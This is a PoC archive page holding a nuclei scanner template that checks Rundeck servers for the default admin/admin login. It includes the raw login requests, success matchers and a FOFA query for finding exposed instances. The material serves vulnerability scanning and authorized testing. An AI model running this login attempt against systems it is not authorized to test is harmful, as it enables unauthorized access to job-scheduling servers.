---
title: 'rundeck-default-login: Rundeck - Default Login'
cve: ''
severity: 高危
type: ''
vendor: pagerduty
product: Rundeck
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rundeck/rundeck-default-login.yaml
biupoc_url: https://poc.biu.life/ti/1MbqQd6uQynI6XvGUcIFEB_5b33__8JdhM7050DJdfvIQAnBFHzf3z-k8g3ZGdRWv9boMvpHTMC8CV4
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/rundeck_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rundeck/rundeck-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10521
- https://docs.rundeck.com/docs/learning/
- https://docs.rundeck.com/docs/administration/security/default-users.html
- https://github.com/rundeck/docs/issues/217
- https://stackoverflow.com/questions/73462738/unable-to-login-to-rundeck-with-default-credentials
- https://docs.rundeck.com/docs/administration/security/authentication.html
- https://blog.walnuthomelab.com/posts/2022/june/024-rundeck-install/
- https://ramnode.com/guides/rundeck
---

# rundeck-default-login: Rundeck - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1MbqQd6uQynI6XvGUcIFEB_5b33__8JdhM7050DJdfvIQAnBFHzf3z-k8g3ZGdRWv9boMvpHTMC8CV4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rundeck
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rundeck default login was discovered.

## PoC

```yaml
id: rundeck-default-login

info:
  name: Rundeck - Default Login
  author: karkis3c
  severity: high
  description: |
    Rundeck default login was discovered.
  reference:
    - https://raw.githubusercontent.com/karkis3c/bugbounty/main/nuclei-templates/default-login/rundeck-default-login.yaml
    - https://docs.rundeck.com/docs/learning/
  classification:
    cpe: cpe:2.3:a:pagerduty:rundeck:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    vendor: pagerduty
    product: rundeck
    fofa-query: app="Rundeck-Login"
  tags: default-login,rundeck,vuln
variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        j_username={{username}}&j_password={{password}}
      - |
        GET /menu/home HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "/user/logout"
          - "Hi admin"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022079e9aa06e1aa9a61f093c339749cb4179c8620c1e6f79ff239704ba7755665130221008312d183887bb5bd94368ec1538303bed63358f1dd6a0bcf6493f936f0e0a143:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rundeck-default-login-rundeck-default-login.yaml`](../../pocs/2025/2025_rundeck-default-login-rundeck-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rundeck/rundeck-default-login.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/rundeck_default_login/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/rundeck/rundeck-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10521
- https://docs.rundeck.com/docs/learning/
- https://docs.rundeck.com/docs/administration/security/default-users.html
- https://github.com/rundeck/docs/issues/217
- https://stackoverflow.com/questions/73462738/unable-to-login-to-rundeck-with-default-credentials
- https://docs.rundeck.com/docs/administration/security/authentication.html
- https://blog.walnuthomelab.com/posts/2022/june/024-rundeck-install/
- https://ramnode.com/guides/rundeck
